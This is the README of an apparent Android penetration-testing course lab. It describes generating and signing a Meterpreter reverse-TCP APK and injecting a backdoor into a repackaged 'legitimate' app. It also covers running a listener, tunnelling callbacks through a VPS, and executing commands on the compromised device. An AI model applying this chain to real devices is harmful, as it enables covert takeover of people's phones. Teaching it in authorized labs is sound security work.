# Android Payload & Post-Exploitation Lab

**Lab:** Mobile security — Android payload generation, signing, deployment, and remote command execution.  
**Environment:** Metasploit Framework, Android (target device or emulator), Linux host.

---

## Table of Contents

- [Objectives](#objectives)
- [Prerequisites](#prerequisites)
- [Project Structure](#project-structure)
- [Quick Start](#quick-start)
- [Lab Procedure](#lab-procedure)
- [Deliverables](#deliverables)
- [Documentation](#documentation)
- [Ethics & Legal](#ethics--legal)

---

## Objectives

By the end of this lab you will be able to:

1. **Generate** an Android Meterpreter reverse-TCP payload using Metasploit (`msfvenom`).
2. **Sign** the APK for installation on Android (v1/v2 signing with `apksigner` or `jarsigner`).
3. **Run a listener** and receive a Meterpreter session when the payload runs on the target.
4. **Execute commands** on the target device via the session (interactive shell or single commands).
5. Understand the end-to-end flow: payload → signing → deployment → callback → post-exploitation.
6. **Inject** a payload into an existing APK (repackaged “legitimate” app) for the class exercise.
7. Use the **tunnel** (VPS) so callbacks work from anywhere and **run-on-target** for full access whenever the reverse_tcp connection is open.

---

## Prerequisites

| Requirement | Purpose |
|-------------|---------|
| **Metasploit Framework** | `msfvenom`, `msfconsole`, `msfrpcd` |
| **OpenJDK 17+** | `keytool`, `jarsigner` for signing |
| **Android build-tools** (recommended) | `apksigner`, `zipalign` — avoids "package appears to be invalid" on Android 7+ |
| **Python 3** + **pymetasploit3** | For `run-on-target.py` (remote command execution) |
| **Android device or emulator** | Target for payload (authorized lab only) |

Install examples (Debian/Ubuntu):

```bash
sudo apt-get install openjdk-17-jdk
pip install -r requirements.txt
```

See [docs/REFERENCE.md](docs/REFERENCE.md) for full tool requirements and paths.

---

## Project Structure

```
lab/
├── README.md              # This file — lab overview and procedure
├── requirements.txt       # Python deps for run-on-target.py
├── apk-tool.sh            # Generate / inject payload, sign APK, start listener (menu)
├── run-on-target.py       # Run commands on target via Meterpreter session (RPC)
├── tunnel/                # VPS tunnel (frps + frpc) for callback from anywhere
│   ├── README.md          # Tunnel setup (VPS + lab machine)
│   ├── frps.toml          # FRP server config (run on VPS)
│   ├── frpc.toml.example  # FRP client config (copy to frpc.toml on lab machine)
│   └── docker-compose.yml # Run frps in Docker on VPS
├── docs/
│   ├── PROCEDURE.md       # Step-by-step demo procedure
│   ├── REFERENCE.md       # Tool reference (apk-tool, run-on-target, options)
│   ├── SCENARIOS.md       # Class scenarios: malicious APK, injected APK, tunnel, full access
│   └── TROUBLESHOOTING.md # Common issues and fixes
└── LAB-REPORT-TEMPLATE.md # Template for lab report submission
```

---

## Quick Start

1. **Generate and sign payload** (use your listener IP and port):

   ```bash
   ./apk-tool.sh generate LHOST=YOUR_IP LPORT=4444 --sign
   ```

2. **Start the listener** (same IP/port):

   ```bash
   ./apk-tool.sh listen LHOST=YOUR_IP LPORT=4444
   ```

3. **Transfer** `fullperm-signed.apk` to the target, install, and run the app. A Meterpreter session opens on your listener.

4. **Run commands on the target** (optional):

   ```bash
   msfrpcd -P yourpassword -S   # in another terminal
   MSFRPC_PASSWORD=yourpassword ./run-on-target.py
   ```

For a full step-by-step walkthrough, see [docs/PROCEDURE.md](docs/PROCEDURE.md).

**Tunnel (VPS):** If your listener is behind NAT, run frps on a VPS and frpc on your machine so the target connects to the VPS and you still get the session. See [tunnel/README.md](tunnel/README.md).

**Class scenarios:** Malicious standalone APK, injected APK (backdoor inside a “legitimate” app), and full access via `run-on-target.py` — see [docs/SCENARIOS.md](docs/SCENARIOS.md).

---

## Lab Procedure

High-level steps (detailed steps are in [docs/PROCEDURE.md](docs/PROCEDURE.md)):

| Step | Action | Tool / Command |
|------|--------|----------------|
| 1 | (Optional) Start tunnel on VPS | `cd tunnel && docker compose up -d`; on lab: frpc + listener |
| 2 | Start listener (LHOST, LPORT) | `./apk-tool.sh listen LHOST=... LPORT=4444` (or 127.0.0.1 if using tunnel) |
| 3 | Generate **or inject** payload with same LHOST/LPORT | `./apk-tool.sh generate ... --sign` or `./apk-tool.sh inject app.apk ... --sign` |
| 4 | Transfer signed APK to target and install | e.g. ADB, USB, or HTTP |
| 5 | Launch app on target | User opens app → callback to listener |
| 6 | Interact with session / run commands | `./run-on-target.py` (full access whenever connection is open) |

---

## Deliverables

For full marks, ensure you can demonstrate and/or document:

- [ ] Payload generated and signed successfully.
- [ ] Listener started and session received when the app runs on the target.
- [ ] At least one command run on the target (e.g. `id`, `cat /proc/version`) and output captured.
- [ ] Short lab report using [LAB-REPORT-TEMPLATE.md](LAB-REPORT-TEMPLATE.md) (objectives, procedure, screenshots, conclusions).

Adjust checklist to match your course requirements.

---

## Documentation

| Document | Description |
|----------|-------------|
| [docs/PROCEDURE.md](docs/PROCEDURE.md) | Step-by-step procedure for the lab demo. |
| [docs/REFERENCE.md](docs/REFERENCE.md) | Full reference for `apk-tool.sh` and `run-on-target.py`. |
| [docs/SCENARIOS.md](docs/SCENARIOS.md) | Class scenarios: malicious APK, injected APK, tunnel, full access. |
| [docs/TROUBLESHOOTING.md](docs/TROUBLESHOOTING.md) | Common errors (e.g. "package appears to be invalid") and fixes. |
| [tunnel/README.md](tunnel/README.md) | VPS tunnel setup so callbacks work from anywhere. |
| [LAB-REPORT-TEMPLATE.md](LAB-REPORT-TEMPLATE.md) | Template for your written lab report. |

---

## Ethics & Legal

- Use **only** in authorized penetration tests and lab environments.
- Unauthorized access to systems is illegal. Obtain explicit permission before testing any device or network.
- Follow your institution’s and course’s acceptable-use policies.
